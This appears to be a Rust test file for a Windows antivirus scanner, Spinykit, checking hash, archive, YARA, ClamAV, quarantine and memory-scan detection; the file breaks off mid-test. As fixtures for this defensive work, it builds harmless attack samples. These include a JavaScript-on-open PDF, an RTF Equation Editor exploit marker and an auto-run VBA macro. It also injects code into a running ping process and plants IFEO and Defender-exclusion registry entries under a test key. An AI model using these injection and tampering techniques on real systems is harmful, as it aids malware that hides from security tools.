use std::collections::{BTreeMap, HashSet};
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::atomic::AtomicBool;

use md5::Md5;
use sha2::{Digest, Sha256};

use crate::engine::{self, Cache, Known, Sigs};
use crate::{store, sys, update};

const BAD: &[u8] = b"pretend this is malware";

/// A temp folder deleted when the test ends, so test files never show up in the user's own scans of %TEMP%.
struct Tmp(PathBuf);
impl std::ops::Deref for Tmp {
    type Target = PathBuf;
    fn deref(&self) -> &PathBuf { &self.0 }
}
impl Drop for Tmp {
    fn drop(&mut self) { let _ = std::fs::remove_dir_all(&self.0); }
}

fn tmp() -> Tmp {
    // the clock alone repeats when parallel tests ask at the same moment, and one test's cleanup then deletes another's files
    static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let n = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
    let k = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let d = std::env::temp_dir().join(format!("spiny-test-{}-{n}-{k}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    Tmp(d)
}

fn sigs(rules: Option<&str>) -> Sigs {
    let mut known = Known::default();
    known.insert(&hex::encode(Sha256::digest(BAD)), "Test-Bad");
    Sigs { known, rules: rules.map(|r| yara_x::compile(r).unwrap()), deep: vec![], norm: None, member: None, clam: None, ver: "v1".into(), changed: vec![] }
}

/// (kind, name, path relative to `dir`) of every finding, sorted.
fn run(dir: &Path, sigs: &Sigs, cache: Option<&Cache>, ignored: &HashSet<String>) -> Vec<(String, String, String)> {
    let mut out = vec![];
    let stop = AtomicBool::new(false);
    engine::scan(engine::walk(vec![dir.into()]), sigs, cache, ignored, &stop, |_, _| {}, |f| {
        let short = f.path.strip_prefix(&format!("{}\\", dir.display())).unwrap_or(&f.path).replace('\\', "/");
        out.push((f.kind.to_string(), f.name, short));
    });
    out.sort();
    out
}

fn t(kind: &str, name: &str, path: &str) -> (String, String, String) {
    (kind.into(), name.into(), path.into())
}

fn zip_bytes(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    for (name, data) in files {
        z.start_file(*name, opts).unwrap();
        z.write_all(data).unwrap();
    }
    z.finish().unwrap().into_inner()
}

#[test]
fn hash_match_in_subfolder_only() {
    let d = tmp();
    std::fs::create_dir(d.join("sub")).unwrap();
    std::fs::write(d.join("sub/bad.bin"), BAD).unwrap();
    std::fs::write(d.join("ok.txt"), b"hello").unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("threat", "Test-Bad", "sub/bad.bin")]);
}

#[test]
fn zip_member_and_nested_zip() {
    let d = tmp();
    std::fs::write(d.join("pack.zip"), zip_bytes(&[("inner/bad.bin", BAD), ("fine.txt", b"ok")])).unwrap();
    let inner = zip_bytes(&[("bad.bin", BAD)]);
    std::fs::write(d.join("outer.zip"), zip_bytes(&[("inner.zip", &inner)])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "outer.zip > inner.zip > bad.bin"),
        t("threat", "Test-Bad", "pack.zip > inner/bad.bin"),
    ]);
}

#[test]
fn office_macros() {
    let d = tmp();
    std::fs::write(d.join("report.docm"), zip_bytes(&[("word/vbaProject.bin", b"vba")])).unwrap();
    std::fs::write(d.join("clean.docx"), zip_bytes(&[("word/document.xml", b"<w/>")])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Office file with macros", "report.docm")]);
}

#[test]
fn document_exploits() {
    let d = tmp();
    std::fs::write(d.join("invoice.pdf"), b"%PDF-1.7\n<</OpenAction<</S/JavaScript/JS(app.alert(1))>>>>").unwrap();
    std::fs::write(d.join("cv.rtf"), b"{\\rtf1{\\object{\\*\\objclass Equation.3}{\\*\\objdata 0105}}}").unwrap();
    std::fs::write(d.join("plain.pdf"), b"%PDF-1.4\n<</Type/Catalog/OpenAction[3 0 R/Fit]>>").unwrap();
    // vbaProject.bin: an OLE2 file with the module source as one all-literal MS-OVBA chunk
    let src = b"Attribute VB_Name = \"M\"\r\nSub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub";
    let mut body = vec![];
    src.chunks(8).for_each(|c| { body.push(0); body.extend_from_slice(c) });
    let mut bin = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1\x01".to_vec();
    bin.extend(((body.len() - 1) as u16 | 0xb000).to_le_bytes());
    bin.extend(body);
    std::fs::write(d.join("order.docm"), zip_bytes(&[("word/vbaProject.bin", &bin)])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Document: Auto-run macro runs commands", "order.docm"),
        t("threat", "Document: PDF runs JavaScript on open", "invoice.pdf"),
        t("threat", "Document: RTF Equation Editor exploit (CVE-2017-11882 / CVE-2018-0802)", "cv.rtf"),
    ]);
}

#[test]
fn yara_rule_and_prefilter() {
    let d = tmp();
    std::fs::write(d.join("x.ps1"), b"xx SPINY_MARKER xx").unwrap(); // script: YARA runs
    std::fs::write(d.join("holiday.jpg"), b"xx SPINY_MARKER xx").unwrap(); // photo: skipped for speed
    std::fs::write(d.join("renamed.jpg"), b"MZ SPINY_MARKER").unwrap(); // program disguised as photo
    let s = sigs(Some(r#"rule Spiny_Test { strings: $a = "SPINY_MARKER" condition: $a }"#));
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("threat", "YARA: Spiny_Test", "renamed.jpg"),
        t("threat", "YARA: Spiny_Test", "x.ps1"),
    ]);
}

#[test]
fn double_extension() {
    let d = tmp();
    std::fs::write(d.join("invoice.pdf.exe"), b"MZ").unwrap();
    std::fs::write(d.join("report.final.pdf"), b"%PDF").unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Double extension", "invoice.pdf.exe")]);
}

#[test]
fn cache_reused_for_unchanged_file() {
    let d = tmp();
    let f = d.join("bad.bin");
    std::fs::write(&f, BAD).unwrap();
    let cdir = tmp();
    let cache = Cache::open(&cdir.join("cache.redb")).unwrap();
    let s = sigs(None);
    run(&d, &s, Some(&cache), &HashSet::new());
    let key = f.to_string_lossy().to_string();
    let mut e = cache.get(&key).unwrap();
    e.sha256 = "0".repeat(64); // tamper the cached hash: an unchanged file must not be re-hashed
    cache.put(&[(key, e)]);
    assert_eq!(run(&d, &s, Some(&cache), &HashSet::new()), []);
}

#[test]
fn ignored_hash_is_silent() {
    let d = tmp();
    std::fs::write(d.join("bad.bin"), BAD).unwrap();
    let ignored = HashSet::from([hex::encode(Sha256::digest(BAD))]);
    assert_eq!(run(&d, &sigs(None), None, &ignored), []);
}

#[test]
fn stop_scans_nothing() {
    let d = tmp();
    std::fs::write(d.join("bad.bin"), BAD).unwrap();
    let (stop, mut n, mut f) = (AtomicBool::new(true), 0, 0);
    engine::scan(engine::walk(vec![d.to_path_buf()]), &sigs(None), None, &HashSet::new(), &stop, |_, _| n += 1, |_| f += 1);
    assert_eq!((n, f), (0, 0));
}

#[test]
fn quarantine_restore_forget() {
    let (d, q) = (tmp(), tmp());
    let f = d.join("bad.bin");
    std::fs::write(&f, BAD).unwrap();
    let qid = store::quarantine(&f.to_string_lossy(), "Test-Bad", &q).unwrap();
    assert!(!f.exists());
    assert_ne!(std::fs::read(q.join(format!("{qid}.bin"))).unwrap(), BAD); // stored scrambled
    assert_eq!(store::list_quarantine(&q)[0]["reason"], "Test-Bad");
    let ignore = q.join("ignore.json");
    store::restore(&qid, &q, &ignore).unwrap();
    assert_eq!(std::fs::read(&f).unwrap(), BAD);
    assert!(store::load_ignore(&ignore).contains(&hex::encode(Sha256::digest(BAD))));
    assert!(store::list_quarantine(&q).is_empty());

    // items quarantined by older versions (one-byte XOR, no "v") still come back; a damaged copy doesn't
    let sha = hex::encode(Sha256::digest(BAD));
    std::fs::write(q.join("old.bin"), BAD.iter().map(|b| b ^ 0x5A).collect::<Vec<u8>>()).unwrap();
    store::write_json(&q.join("old.json"), &serde_json::json!({"path": d.join("old.bin"), "sha256": sha})).unwrap();
    store::restore("old", &q, &ignore).unwrap();
    assert_eq!(std::fs::read(d.join("old.bin")).unwrap(), BAD);
    std::fs::write(q.join("bent.bin"), b"not it").unwrap();
    store::write_json(&q.join("bent.json"), &serde_json::json!({"path": d.join("bent.bin"), "sha256": sha, "v": 2})).unwrap();
    assert!(store::restore("bent", &q, &ignore).is_err());
    assert!(!d.join("bent.bin").exists());
    store::forget("bent", &q);

    // a finding inside an archive moves the whole archive
    std::fs::write(d.join("a.zip"), b"zip").unwrap();
    let qid = store::quarantine(&format!("{} > x.exe", d.join("a.zip").display()), "r", &q).unwrap();
    assert!(!d.join("a.zip").exists());
    store::forget(&qid, &q);
    assert!(store::list_quarantine(&q).is_empty());
}

#[test]
fn settle_waits_until_stable() {
    let d = tmp();
    let f = d.join("new.exe");
    std::fs::write(&f, b"MZ").unwrap();
    let mut pending = store::Pending::from([(f.clone(), None), (d.join("gone.exe"), None)]);
    assert!(store::settle(&mut pending).is_empty()); // first look: maybe still downloading
    assert_eq!(pending.len(), 1); // vanished file dropped
    std::fs::write(&f, b"MZ more").unwrap();
    assert!(store::settle(&mut pending).is_empty()); // still growing
    assert_eq!(store::settle(&mut pending), [f]);
    assert!(pending.is_empty()); // handed out once
}

#[test]
fn changed_signature_files_are_noticed() {
    let d = tmp();
    std::fs::write(d.join("hashes.txt"), format!("{}\n", hex::encode(Sha256::digest(BAD)))).unwrap();
    let rules = yara_x::compile("rule t { condition: true }").unwrap();
    std::fs::write(d.join("rules.yrx"), update::seal(&rules).unwrap()).unwrap();
    // an install from before the hashes were recorded: nothing to compare with
    assert!(update::load_sigs(&d, false).changed.is_empty());
    store::write_json(&d.join("version.json"), &serde_json::json!({"files": update::sig_file_hashes(&d)})).unwrap();
    assert!(update::load_sigs(&d, false).changed.is_empty());
    std::fs::OpenOptions::new().append(true).open(d.join("rules.yrx")).unwrap().write_all(b"x").unwrap();
    std::fs::remove_file(d.join("hashes.txt")).unwrap();
    assert_eq!(update::load_sigs(&d, false).changed, ["hashes.txt", "rules.yrx"]);
}

#[test]
fn removed_autostart_entry_is_put_back() {
    use windows_sys::Win32::System::Registry::*;
    let key = format!(r"Software\SpinykitTest-{}\Run", std::process::id()); // never the real Run key
    assert!(sys::ensure_autostart(&key, "Spinykit")); // missing: written
    assert!(sys::get_autostart_in(&key, "Spinykit"));
    assert!(!sys::ensure_autostart(&key, "Spinykit")); // present: left alone
    sys::set_autostart_in(&key, false, "Spinykit");
    assert!(sys::ensure_autostart(&key, "Spinykit"));
    unsafe { RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(format!(r"Software\SpinykitTest-{}", std::process::id())).as_ptr()) };
}

#[test]
fn entries_that_block_spinykit() {
    use windows_sys::Win32::System::Registry::*;
    let test = format!(r"Software\SpinykitTest-self-{}\", std::process::id());
    let set = |path: &str, name: &str, kind: u32, data: &[u8]| unsafe {
        assert_eq!(RegSetKeyValueW(HKEY_CURRENT_USER, sys::wide(format!("{test}{path}")).as_ptr(), sys::wide(name).as_ptr(), kind,
                                   data.as_ptr() as _, data.len() as u32), 0);
    };
    let wide_bytes = |s: &str| sys::wide(s).iter().flat_map(|c| c.to_le_bytes()).collect::<Vec<u8>>();
    // the machine-wide keys, planted under a throwaway HKCU key (tests never write HKLM)
    set(r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\spinykit.exe", "Debugger", REG_SZ, &wide_bytes("svchost.exe"));
    let excl = r"SOFTWARE\Microsoft\Windows Defender\Exclusions";
    set(&format!(r"{excl}\Paths"), &store::data_dir().to_string_lossy(), REG_DWORD, &0u32.to_le_bytes());
    set(&format!(r"{excl}\Paths"), r"C:\Games", REG_DWORD, &0u32.to_le_bytes()); // not ours: not this check's business
    set(&format!(r"{excl}\Processes"), "Spinykit.exe", REG_DWORD, &0u32.to_le_bytes());
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\DisallowRun", "1", REG_SZ, &wide_bytes("spinykit.exe"));
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\DisallowRun", "2", REG_SZ, &wide_bytes("game.exe"));
    let found = engine::self_tamper_findings((false, &test), &test);
    unsafe { RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(test.trim_end_matches('\\')).as_ptr()) };
    let mut got: Vec<String> = found.iter().map(|f| format!("{} {}", f.kind, f.name)).collect();
    got.sort();
    assert_eq!(got, [
        format!("threat Microsoft Defender excludes Spinykit: {}", store::data_dir().display()),
        "threat Microsoft Defender excludes Spinykit: Spinykit.exe".into(),
        "threat Spinykit is blocked from starting (DisallowRun policy)".into(),
        "threat Spinykit is blocked from starting (IFEO debugger svchost.exe)".into(),
    ], "{found:?}");
}

#[test]
fn stopped_folder_watcher_is_restarted() {
    let d = tmp();
    let w = d.join("watched");
    std::fs::create_dir(&w).unwrap();
    let (tx, rx) = crossbeam_channel::unbounded();
    let mut watchers = sys::Watchers::new(tx);
    watchers.add(w.clone(), true);
    std::thread::sleep(std::time::Duration::from_millis(300));
    // the folder goes away under the watcher (malware deleting and recreating a watched folder): its thread ends
    std::fs::remove_dir_all(&w).unwrap();
    std::fs::create_dir(&w).unwrap();
    let end = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while watchers.revive().is_empty() {
        assert!(std::time::Instant::now() < end, "watcher never stopped or wasn't restarted");
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    let f = w.join("new.exe");
    loop {
        std::fs::write(&f, b"MZ").unwrap();
        match rx.recv_deadline((std::time::Instant::now() + std::time::Duration::from_millis(250)).min(end)) {
            Ok(p) if p == f => break,
            _ => assert!(std::time::Instant::now() < end, "restarted watcher reports nothing"),
        }
    }
}

#[test]
fn watch_reports_changes_in_subfolders() {
    let d = tmp();
    std::fs::create_dir_all(d.join("a/b")).unwrap();
    let (tx, rx) = crossbeam_channel::unbounded();
    sys::watch(d.to_path_buf(), true, tx);
    let f = d.join(r"a\b\new.exe");
    // the watcher starts on its own thread and gives no ready signal: write until it reports the file
    // (a busy machine, e.g. the test suite in parallel, can take well over 200 ms to start it)
    let end = std::time::Instant::now() + std::time::Duration::from_secs(10);
    loop {
        std::fs::write(&f, b"MZ").unwrap();
        let next = (std::time::Instant::now() + std::time::Duration::from_millis(250)).min(end);
        match rx.recv_deadline(next) {
            Ok(p) if p == f => break,
            _ => assert!(std::time::Instant::now() < end, "no change reported for {}", f.display()),
        }
    }
}

#[test]
fn decoys_are_hidden_valid_docx_and_repaired() {
    use std::os::windows::fs::MetadataExt;
    let d = tmp();
    let (docs, desk) = (d.join("Documents"), d.join("Desktop"));
    std::fs::create_dir_all(&docs).unwrap();
    std::fs::create_dir_all(&desk).unwrap();
    let bait = store::decoy_bytes();
    let dirs = [docs.clone(), desk.clone(), d.join("missing")];
    let decoys = store::place_decoys(&dirs, &bait);
    assert_eq!(decoys, [docs.join(store::DECOY), desk.join(store::DECOY)]);
    for p in &decoys {
        assert!(std::fs::metadata(p).unwrap().file_attributes() & 2 != 0); // hidden
        assert!(!store::decoy_changed(p, &bait));
    }
    let mut z = zip::ZipArchive::new(std::fs::File::open(&decoys[0]).unwrap()).unwrap();
    assert!(z.by_name("word/document.xml").is_ok());
    drop(z);
    assert!(run(&docs, &sigs(None), None, &HashSet::new()).is_empty()); // our own decoy never looks bad in a scan
    std::fs::write(&decoys[0], b"encrypted!").unwrap(); // write keeps the hidden attribute
    std::fs::rename(&decoys[1], desk.join("x.locked")).unwrap();
    assert!(store::decoy_changed(&decoys[0], &bait) && store::decoy_changed(&decoys[1], &bait));
    store::place_decoys(&dirs, &bait);
    assert!(decoys.iter().all(|p| !store::decoy_changed(p, &bait)));
    assert_eq!(std::fs::read_dir(&desk).unwrap().count(), 2); // no temp file left behind
}

#[test]
fn lockers_names_the_process_holding_a_file() {
    let d = tmp();
    let f = d.join("held.docx");
    let held = std::fs::File::create(&f).unwrap();
    let who = sys::lockers(&f);
    assert!(who.iter().any(|(pid, exe)| *pid == std::process::id() && exe.to_lowercase().ends_with(".exe")), "{who:?}");
    drop(held);
    assert!(sys::lockers(&f).is_empty());
}

#[test]
fn seven_zip_and_tar_gz_via_bsdtar() {
    let d = tmp();
    let src = tmp();
    std::fs::create_dir(src.join("deep")).unwrap();
    std::fs::write(src.join("deep/bad.bin"), BAD).unwrap();
    let tar = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\tar.exe");
    for (fmt, name) in [("--format=7zip", "pack.7z"), ("-z", "pack.tar.gz")] {
        let ok = std::process::Command::new(&tar).args(["-c", fmt, "-f"]).arg(d.join(name)).arg("-C").arg(&*src).arg("deep").status().unwrap();
        assert!(ok.success());
    }
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "pack.7z > deep/bad.bin"),
        t("threat", "Test-Bad", "pack.tar.gz > deep/bad.bin"),
    ]);
}

#[test]
fn clam_index_from_cvd() {
    let d = tmp();
    let (good, sect) = (b"clam test sample".as_slice(), b"section bytes".as_slice());
    let md5 = hex::encode(Md5::digest(BAD));
    let sha = hex::encode(Sha256::digest(good));
    let files = [
        ("main.hdb", format!("{md5}:{}:Clam.Test-Md5\n", BAD.len())),
        ("main.hsb", format!("{sha}:{}:Clam.Test-Sha\n", good.len())),
        ("main.mdb", format!("{}:{}:Clam.Test-Sect\n", sect.len(), hex::encode(Md5::digest(sect)))),
        ("main.fp", format!("{sha}:{}:fp\n", good.len())),
    ];
    let cvd = d.join("clamav");
    std::fs::create_dir(&cvd).unwrap();
    for name in ["main.cvd", "daily.cvd"] {
        let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
        {
            let mut tb = tar::Builder::new(&mut gz);
            for (n, text) in files.iter().filter(|_| name == "main.cvd") {
                let mut h = tar::Header::new_gnu();
                h.set_size(text.len() as u64);
                h.set_cksum();
                tb.append_data(&mut h, n, text.as_bytes()).unwrap();
            }
            tb.finish().unwrap();
        }
        let mut raw = format!("ClamAV-VDB:x:{}:", if name == "main.cvd" { 62 } else { 27000 }).into_bytes();
        raw.resize(512, b' ');
        raw.extend(gz.finish().unwrap());
        std::fs::write(cvd.join(name), raw).unwrap();
    }
    let (folder, version, count) = update::update_clam(&d).unwrap();
    assert_eq!((folder.as_str(), version.as_str(), count), ("clam-62-27000", "62-27000", 3));
    let clam = engine::Clam::open(&d.join(&folder)).unwrap();
    assert_eq!(clam.len(), 3);
    let mut s = sigs(None);
    s.known = Known::default();
    s.clam = Some(clam);
    let files = tmp();
    std::fs::write(files.join("x.bin"), BAD).unwrap();
    std::fs::write(files.join("trusted.bin"), good).unwrap(); // on the FP list: silent
    // a PE whose single section matches the .mdb entry
    let mut pe = vec![0u8; 0x200];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3C] = 0x40;
    pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    pe[0x46] = 1; // one section
    let sec = 0x40 + 24; // optional header size 0
    pe[sec..sec + 5].copy_from_slice(b".text");
    pe[sec + 16..sec + 20].copy_from_slice(&(sect.len() as u32).to_le_bytes());
    pe[sec + 20..sec + 24].copy_from_slice(&0x100u32.to_le_bytes());
    pe[0x100..0x100 + sect.len()].copy_from_slice(sect);
    std::fs::write(files.join("prog.dat"), pe).unwrap();
    assert_eq!(run(&files, &s, None, &HashSet::new()), [
        t("threat", "ClamAV: Clam.Test-Md5", "x.bin"),
        t("threat", "ClamAV: Clam.Test-Sect", "prog.dat"),
    ]);
}

#[test]
fn bad_rules_are_skipped_not_fatal() {
    let src = "import \"pe\"\nrule Good { strings: $a = \"x\" condition: $a }\nrule Broken { condition: nope( }\nrule Good2 { condition: pe.number_of_sections > 0 }\n";
    let (rules, skipped) = update::compile_rules(src);
    assert_eq!((rules.iter().len(), skipped), (2, 1));
}

#[test]
fn shipped_list_has_eicar() {
    let k = Known::parse(include_str!("../../hashes.txt"));
    assert!(k.get(update::EICAR).is_some());
}

#[test]
fn running_programs_include_this_test() {
    let me = std::env::current_exe().unwrap().canonicalize().unwrap();
    let progs: BTreeMap<PathBuf, Vec<u32>> = sys::running_programs().into_iter().map(|(p, v)| (p.canonicalize().unwrap_or(p), v)).collect();
    assert!(progs[&me].contains(&std::process::id()));
}

#[test]
fn mark_of_the_web_and_signature() {
    let d = tmp();
    let f = d.join("tool.exe");
    std::fs::write(&f, b"MZ unsigned").unwrap();
    assert!(!sys::from_internet(&f));
    std::fs::write(format!("{}:Zone.Identifier", f.display()), "[ZoneTransfer]\nZoneId=3\n").unwrap();
    assert!(sys::from_internet(&f));
    assert!(!sys::is_signed(&f));
    let s = sigs(None);
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("suspicious", "Unsigned program from the internet", "tool.exe")]);
    let explorer = PathBuf::from(std::env::var("SystemRoot").unwrap()).join("explorer.exe");
    let curl = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\curl.exe");
    assert!(sys::is_signed(&explorer) || sys::is_signed(&curl));
}

#[test]
fn memory_scan_finds_marker_in_running_process() {
    // the marker is assembled at runtime, so it exists in the child's memory but not on its command line
    let mut child = std::process::Command::new("powershell")
        .args(["-NoProfile", "-Command", "$x = 'SPINY' + '_MEM_' + ('MARKER' * 2); Start-Sleep 30"])
        .spawn().unwrap();
    let rules = r#"rule Mem_Test { strings: $a = "SPINY_MEM_MARKERMARKER" wide ascii condition: $a }"#;
    // a path that doesn't exist: treated as an unsigned program (all memory read) whose file was deleted
    let progs = BTreeMap::from([(PathBuf::from("C:/fake/unsigned.exe"), vec![child.id()])]);
    let s = sigs(Some(rules));
    let mut hits = vec![];
    for _ in 0..20 { // PowerShell takes a while to start on a busy machine
        std::thread::sleep(std::time::Duration::from_secs(1));
        hits = engine::scan_memory(&progs, &s, &AtomicBool::new(false));
        if hits.len() > 1 { break }
    }
    let _ = child.kill();
    assert_eq!(hits.iter().map(|f| (f.kind, f.name.as_str())).collect::<Vec<_>>(),
               [("suspicious", "Program file deleted while running"), ("threat", "Memory YARA: Mem_Test")]);
}

#[test]
fn injected_code_and_patched_module_in_another_process() {
    use windows_sys::Win32::System::{Diagnostics::Debug::WriteProcessMemory, Memory::*, ProcessStatus::K32EnumProcessModulesEx, Threading::*};
    let ping = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\PING.EXE");
    let spawn = || std::process::Command::new(&ping).args(["-n", "30", "127.0.0.1"]).stdout(std::process::Stdio::null()).spawn().unwrap();
    let (mut victim, mut clean) = (spawn(), spawn());
    std::thread::sleep(std::time::Duration::from_millis(500));
    // a reflectively loaded DLL: PE headers and a marker in fresh writable+executable memory
    let mut pe = vec![0u8; 4096];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3C] = 0x80;
    pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    pe[0x86] = 1; // one section
    pe[0x94] = 0xF0; // optional header size
    pe[0x188..0x18D].copy_from_slice(b".text");
    pe[0x198..0x19C].copy_from_slice(&0x200u32.to_le_bytes()); // raw size
    pe[0x19C..0x1A0].copy_from_slice(&0x200u32.to_le_bytes()); // raw offset
    pe[0x200..0x216].copy_from_slice(b"SPINY_MEM_MARKERMARKER");
    unsafe {
        let h = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, 0, victim.id());
        assert!(!h.is_null());
        let mem = VirtualAllocEx(h, std::ptr::null(), 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        assert!(!mem.is_null());
        assert!(WriteProcessMemory(h, mem, pe.as_ptr() as _, 4096, std::ptr::null_mut()) != 0);
        // hollowing-style change to ping's own image: one byte of its DOS stub text
        let (mut main, mut needed) = (std::ptr::null_mut(), 0u32);
        assert!(K32EnumProcessModulesEx(h, &mut main, size_of::<usize>() as u32, &mut needed, 3) != 0);
        let mut was = 0u32;
        assert!(VirtualProtectEx(h, main as _, 4096, PAGE_READWRITE, &mut was) != 0);
        assert!(WriteProcessMemory(h, (main as usize + 0x50) as _, b"X".as_ptr() as _, 1, std::ptr::null_mut()) != 0);
        windows_sys::Win32::Foundation::CloseHandle(h);
    }
    let rules = r#"rule Mem_Test { strings: $a = "SPINY_MEM_MARKERMARKER" condition: $a }"#;
    // ping is signed by Windows: only its suspicious regions are read
    let progs = BTreeMap::from([(ping.clone(), vec![victim.id(), clean.id()])]);
    let hits = engine::scan_memory(&progs, &sigs(Some(rules)), &AtomicBool::new(false));
    let (_, _) = (victim.kill(), clean.kill());
    let mut names: Vec<String> = hits.iter().map(|f| format!("{} {}", f.kind, f.name.to_lowercase())).collect();
    names.sort();
    let v = victim.id();
    assert_eq!(names, [
        format!("suspicious injected code in memory (pid {v})"),
        format!("suspicious module changed in memory: {} (pid {v})", ping.display().to_string().to_lowercase()),
        "threat memory yara: mem_test".to_string(),
    ], "{hits:?}");
}

#[test]
fn autostart_roundtrip() {
    sys::set_autostart(true, "SpinykitTest");
    let on = sys::get_autostart("SpinykitTest");
    sys::set_autostart(false, "SpinykitTest");
    assert!(on);
    assert!(!sys::get_autostart("SpinykitTest"));
}

/// Real download + full signature load + a scan of Program Files, printing time and peak RAM.
/// Run by hand: cargo test --release real_signatures -- --ignored --nocapture
#[test]
#[ignore]
fn real_signatures_and_ram() {
    let real = store::data_dir();
    // SPINY_REBUILD=<empty folder>: body rules compiled anew from the ClamAV databases in a copy of the signature
    // files there; a later run with the same folder reuses them, so two builds compare on the same rules
    let copy = Tmp(std::env::var("SPINY_REBUILD").map(PathBuf::from).unwrap_or_else(|_| tmp().0.clone()));
    let dir = if std::env::var("SPINY_REBUILD").is_ok() && copy.join("body-0.yrx").exists() {
        let keep = copy.0.clone();
        std::mem::forget(copy); // not deleted: the next run reuses it
        keep
    } else if std::env::var("SPINY_REBUILD").is_ok() {
        std::fs::create_dir_all(&copy.0).unwrap();
        for e in std::fs::read_dir(&real).unwrap().flatten() {
            let n = e.file_name().to_string_lossy().to_string();
            if e.path().is_file() && !n.starts_with("body-") && n != "cache.redb" && !n.starts_with("inner-") {
                std::fs::copy(e.path(), copy.join(&n)).unwrap();
            } else if n == "clamav" || n.starts_with("clam-") {
                std::fs::create_dir_all(copy.join(&n)).unwrap();
                for f in std::fs::read_dir(e.path()).unwrap().flatten().filter(|f| f.path().is_file()) {
                    std::fs::copy(f.path(), copy.join(&n).join(f.file_name())).unwrap();
                }
            }
        }
        let t0 = std::time::Instant::now();
        let (src, ok, total) = crate::clamyara::convert(&copy.join("clamav")).unwrap();
        update::save_body_rules(&copy, &src).unwrap();
        println!("rebuilt {ok} of {total} body rules in {:?}", t0.elapsed());
        let keep = copy.0.clone();
        std::mem::forget(copy);
        keep
    } else {
        real
    };
    let t0 = std::time::Instant::now();
    let meta = if std::env::var("SPINY_NO_UPDATE").is_ok() { serde_json::Value::Null } else { update::update_signatures(&dir).unwrap() };
    println!("update {:?} (peak ram {} MB): {meta}", t0.elapsed(), peak_ram_mb());
    let t0 = std::time::Instant::now();
    let s = update::load_sigs(&dir, std::env::var("SPINY_LIGHT").is_err());
    println!("load {:?}: hashes={} rules={}+{} clam={} ver={} | ram {} MB", t0.elapsed(), s.known.len(),
             s.rules.as_ref().map_or(0, |r| r.iter().len()), s.deep.iter().map(|r| r.iter().len()).sum::<usize>(), s.clam.as_ref().map_or(0, |c| c.len()), s.ver, ram_mb());
    let target = std::env::var("SPINY_SCAN").unwrap_or_else(|_| r"C:\Program Files".into());
    let cache_dir = tmp();
    let cache = Cache::open(&cache_dir.join("c.redb")).unwrap();
    let (stop, mut n, mut peak, mut found) = (AtomicBool::new(false), 0u64, 0u64, 0);
    let t0 = std::time::Instant::now();
    engine::scan(engine::walk(vec![target.into()]), &s, Some(&cache), &HashSet::new(), &stop,
        |_, _| { n += 1; if n % 1000 == 0 { peak = peak.max(ram_mb()); } }, |f| { found += 1; println!("  {} {} {}", f.kind, f.name, f.path); });
    println!("scan {n} files in {:?}, findings={found}, peak ram {peak} MB, end {} MB", t0.elapsed(), ram_mb());
    // SPINY_PROFILE=1: where the time went, summed over all scan threads
    let mut p = engine::PROFILE.lock().unwrap().clone();
    p.sort_by_key(|e| std::cmp::Reverse(e.1));
    for (stage, ns, calls) in p {
        println!("  {stage:<24} {:>9.1} s  {calls:>8} calls", ns as f64 / 1e9);
    }
}

fn peak_ram_mb() -> u64 {
    ram_mb_of(true)
}

fn ram_mb() -> u64 {
    ram_mb_of(false)
}

fn ram_mb_of(peak: bool) -> u64 {
    #[repr(C)]
    #[derive(Default)]
    struct Pmc { cb: u32, faults: u32, peak_ws: usize, ws: usize, a: usize, b: usize, c: usize, d: usize, pagefile: usize, peak_pagefile: usize }
    #[link(name = "kernel32")]
    unsafe extern "system" {
        fn GetCurrentProcess() -> *mut std::ffi::c_void;
        fn K32GetProcessMemoryInfo(p: *mut std::ffi::c_void, m: *mut Pmc, cb: u32) -> i32;
    }
    let mut m = Pmc { cb: size_of::<Pmc>() as u32, ..Default::default() };
    unsafe { K32GetProcessMemoryInfo(GetCurrentProcess(), &mut m, m.cb) };
    ((if peak { m.peak_pagefile } else { m.pagefile }) >> 20) as u64 // private bytes
}

#[test]
fn autostart_command_lines() {
    let d = tmp();
    let (a, b) = (d.join("my app.exe"), d.join("evil.dll"));
    std::fs::write(&a, b"MZ").unwrap();
    std::fs::write(&b, b"MZ").unwrap();
    assert_eq!(sys::files_in_command(&format!("\"{}\" --minimized", a.display())), [a.clone()]);
    assert_eq!(sys::files_in_command(&format!("{} --x", a.display())), [a.clone()]); // unquoted, with a space
